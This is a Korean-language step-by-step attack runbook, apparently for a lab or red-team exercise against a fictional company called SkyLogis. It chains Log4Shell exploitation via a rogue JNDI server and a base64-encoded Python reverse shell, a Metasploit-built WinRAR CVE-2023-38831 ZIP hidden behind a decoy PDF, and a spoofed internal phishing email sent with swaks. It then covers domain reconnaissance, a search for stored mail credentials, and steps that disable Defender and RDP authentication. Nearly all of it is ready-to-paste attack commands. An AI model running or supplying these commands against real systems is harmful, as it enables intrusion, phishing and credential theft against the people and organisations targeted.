# Stage 2 — 복붙 명령어 모음

> Stage 1 셸이 살아 있어야 한다. 순서대로 복사-붙여넣기.

---

## 0. tmux 창 구성 (Kali)

```
tmux new-session -d -s stage2 -n tunnel
tmux new-window -t stage2 -n listener
tmux new-window -t stage2 -n jndi
tmux new-window -t stage2 -n trigger
tmux attach -t stage2
```

---

## 1. SSH 리버스 터널 (tmux:tunnel)

```
ssh -N -R 0.0.0.0:1389:localhost:1389 -R 0.0.0.0:8888:localhost:8888 -R 0.0.0.0:4444:localhost:4444 -i ~/.ssh/id_ed25519 ubuntu@43.201.74.223
```

> 포트 충돌 시 먼저 정리:
> `ssh -i ~/.ssh/id_ed25519 ubuntu@43.201.74.223 "sudo fuser -k 1389/tcp 8888/tcp 4444/tcp"`

---

## 2. nc 리스너 (tmux:listener)

```
nc -lvnp 4444
```

---

## 3. rogue-jndi (tmux:jndi)

```
java -jar /opt/rogue-jndi/target/RogueJndi-1.1.jar --command "python3 -c exec(__import__('base64').b64decode(b'aW1wb3J0IHNvY2tldCxzdWJwcm9jZXNzLG9zO3M9c29ja2V0LnNvY2tldCgpO3MuY29ubmVjdCgoIjEwLjMwLjEwLjIwIiw0NDQ0KSk7b3MuZHVwMihzLmZpbGVubygpLDApO29zLmR1cDIocy5maWxlbm8oKSwxKTtvcy5kdXAyKHMuZmlsZW5vKCksMik7c3VicHJvY2Vzcy5jYWxsKFsiL2Jpbi9iYXNoIiwiLWkiXSk=').decode())" --hostname 10.30.10.20 --ldapPort 1389 --httpPort 8888
```

---

## 4. JNDI 트리거 → 웹 EC2 셸 획득 (tmux:trigger)

```
curl -sk "https://skylogis.co/api/shipments?trackingNo=SL-202612-000001" -H 'X-Api-Version: ${jndi:ldap://10.30.10.20:1389/o=reference}' -o /dev/null -w "%{http_code}"
```

> tmux:listener에 웹 EC2 셸 연결 확인

---

## 5. 미끼 PDF 생성 (Kali 새 터미널)

```
mkdir -p /tmp/cve-test
python3 -c "
stream=(b'BT\n/F1 18 Tf\n150 720 Td\n(SkyLogis Co., Ltd.) Tj\n'
b'/F1 14 Tf\n0 -35 Td\n(2026. 12. Settlement Summary) Tj\n'
b'/F1 11 Tf\n0 -50 Td\n(Document ID : FIN-2026-1209-003) Tj\n'
b'0 -20 Td\n(Date        : 2026-12-09) Tj\n'
b'0 -20 Td\n(Department  : Management Support) Tj\n'
b'0 -20 Td\n(Prepared by : Lee Junho) Tj\n0 -40 Td\n'
b'/F1 12 Tf\n(Item                          Amount \\\\(KRW\\\\)) Tj\n'
b'0 -5 Td\n(________________________________________) Tj\n'
b'0 -18 Td\n(Transport revenue          142,350,000) Tj\n'
b'0 -18 Td\n(Warehouse fees              38,700,000) Tj\n'
b'0 -18 Td\n(Partner settlement         -95,200,000) Tj\n'
b'0 -18 Td\n(Operating expenses         -31,480,000) Tj\n'
b'0 -5 Td\n(________________________________________) Tj\n'
b'0 -18 Td\n(Net total                   54,370,000) Tj\n'
b'0 -40 Td\n/F1 10 Tf\n'
b'(Please review the above and reply by end of business today.) Tj\nET\n')
slen=len(stream);objs=[];body=b'%PDF-1.4\n'
objs.append(len(body));body+=b'1 0 obj<</Type/Catalog/Pages 2 0 R>>endobj\n'
objs.append(len(body));body+=b'2 0 obj<</Type/Pages/Kids[3 0 R]/Count 1>>endobj\n'
objs.append(len(body));body+=b'3 0 obj<</Type/Page/MediaBox[0 0 612 792]/Parent 2 0 R/Resources<</Font<</F1 4 0 R>>>>/Contents 5 0 R>>endobj\n'
objs.append(len(body));body+=b'4 0 obj<</Type/Font/Subtype/Type1/BaseFont/Helvetica>>endobj\n'
objs.append(len(body));body+=b'5 0 obj<</Length '+str(slen).encode()+b'>>\nstream\n'+stream+b'endstream\nendobj\n'
xref_pos=len(body);xref=b'xref\n0 6\n0000000000 65535 f \n'
for o in objs:xref+=f'{o:010d} 00000 n \n'.encode()
xref+=b'trailer<</Size 6/Root 1 0 R>>\nstartxref\n'+str(xref_pos).encode()+b'\n%%EOF'
open('/tmp/cve-test/report.pdf','wb').write(body+xref)
print('PDF created')
"
```

---

## 6. Metasploit ZIP 빌드 (Kali 새 터미널)

```
msfconsole -q
```

```
use exploit/windows/fileformat/winrar_cve_2023_38831
set INPUT_FILE /tmp/cve-test/report.pdf
set FILENAME report.pdf
set OUTPUT_FILE cve-msf.zip
set PAYLOAD windows/x64/shell_reverse_tcp
set LHOST 10.30.10.20
set LPORT 4444
exploit
exit
```

---

## 7. ZIP 반입 준비 (Kali)

rogue-jndi(tmux:jndi)를 Ctrl+C로 끄고, 같은 창에서:

```
cp ~/.msf4/local/cve-msf.zip /tmp/cve-test/settlement.zip
cd /tmp/cve-test && python3 -m http.server 8888
```

---

## 8. swaks + ZIP 다운로드 (웹 EC2 리버스셸)

```
curl -s -o /tmp/swaks https://raw.githubusercontent.com/jetmore/swaks/develop/swaks && chmod +x /tmp/swaks
```

```
curl -s -o /tmp/settlement.zip http://10.30.10.20:8888/settlement.zip
cp /tmp/settlement.zip "/tmp/12월 결산 제출 문서.zip"
```

**확인:**

```
ls -la /tmp/swaks "/tmp/12월 결산 제출 문서.zip"
```

---

## 9. 피싱 메일 발송 (웹 EC2 리버스셸)

```
/tmp/swaks --to kang.hw@skylogis.co --from lee.jh@skylogis.co --server 10.20.30.10 --port 25 --h-From "이준호 <lee.jh@skylogis.co>" --h-Subject "12월 결산 서류 보내드립니다" --body "강현우 대리님, 안녕하세요. 물류운영팀 이준호입니다. 요청하신 12월 결산 관련 서류 정리하여 첨부드립니다. 확인 후 회신 부탁드립니다. 감사합니다." --attach "@/tmp/12월 결산 제출 문서.zip"
```

> `250 Queued` 확인.

---

## 10. 리스너 전환 (Kali)

rogue-jndi 다시 띄울 필요 없음. HTTP 서버(8888)를 Ctrl+C로 끄고.
Stage 1 nc를 Ctrl+C로 끄고 (tmux:listener), 같은 창에서:

```
nc -lvnp 4444
```

---

## 11. 사용자 행위 (SKY-PC01 — 강현우 역할)

> Defender 실시간 보호를 먼저 꺼야 한다: Windows 보안 → 바이러스 및 위협 방지 → 설정 관리 → 실시간 보호 끄기

1. Thunderbird 열기 → `kang.hw@skylogis.co` 메일 확인
2. 첨부 `12월 결산 제출 문서.zip` 저장 또는 열기
3. WinRAR로 열기 → `report.pdf` 더블클릭 (압축 풀지 않고 WinRAR 안에서)
4. 더블클릭 시각 기록 (UTC)

> Kali nc에 `C:\Users\EMP-014\Downloads>` 셸 도착 확인

---

## 12. PC 정찰 (Kali nc에 도착한 SKY-PC01 셸)

```
whoami /all
ipconfig /all
nltest /dclist:skylogis.local
net group "Domain Admins" /domain
```

```
cmdkey /list
dir "%APPDATA%\Thunderbird\Profiles\" /s /b | findstr logins.json
```

---

## 완료 확인

- [ ] 미끼 PDF 생성 (결산 보고서 형태)
- [ ] Metasploit ZIP 빌드 (LHOST=10.30.10.20)
- [ ] swaks + ZIP 반입 성공
- [ ] 피싱 메일 발송 완료 (250 Queued)
- [ ] SKY-PC01 리버스셸 획득 (EMP-014 강현우)
- [ ] PC 정찰 완료 (도메인 정보)
- [ ] 시각 기록 (메일 발송, 클릭, 셸 연결)

---

## 참고: 네트워크 사전 설정

Stage 2 실행 전 아래 설정이 완료되어 있어야 한다 (온프레미스 → C2 EC2 경로 개통):

### Gateway EC2 iptables

```
sudo iptables -A FORWARD -s 10.20.0.0/16 -d 10.30.10.0/24 -j ACCEPT
sudo iptables -A FORWARD -s 10.30.10.0/24 -d 10.20.0.0/16 -j ACCEPT
sudo iptables -t nat -A POSTROUTING -s 10.20.0.0/16 -d 10.30.10.0/24 -j MASQUERADE
```

### Gateway EC2 Security Group

- All traffic from `10.30.10.0/24` 인바운드 허용

### C2 EC2 Security Group

- TCP `4444` from `0.0.0.0/0` 인바운드 허용
- All traffic from `10.30.10.0/24` 인바운드 허용 (SharpHound 등 HTTP 서빙용)

### VPC 라우트 테이블 (skylogis-rt-public)

- `10.20.0.0/16` → `eni-0f266017bb27c709c` (skylogis-gw-eni) — C2 EC2 → 내부망 경로

### pfSense OPT_WG 룰

- Pass TCP, Source any, Dest WORK subnets, Port 3389 — Cloud → WORK RDP 허용

### SKY-PC01 (VM 콘솔에서)

- 원격 데스크톱 활성화 (설정 → 시스템 → 원격 데스크톱)
- NLA 비활성화: `reg add "HKLM\...\WinStations\RDP-Tcp" /v UserAuthentication /t REG_DWORD /d 0 /f`
- 방화벽 RDP 허용: `netsh advfirewall firewall add rule name="Allow RDP" dir=in action=allow protocol=TCP localport=3389`

> iptables 룰은 EC2 재부팅 시 초기화됨. 영구 적용: `sudo iptables-save | sudo tee /etc/iptables/rules.v4`
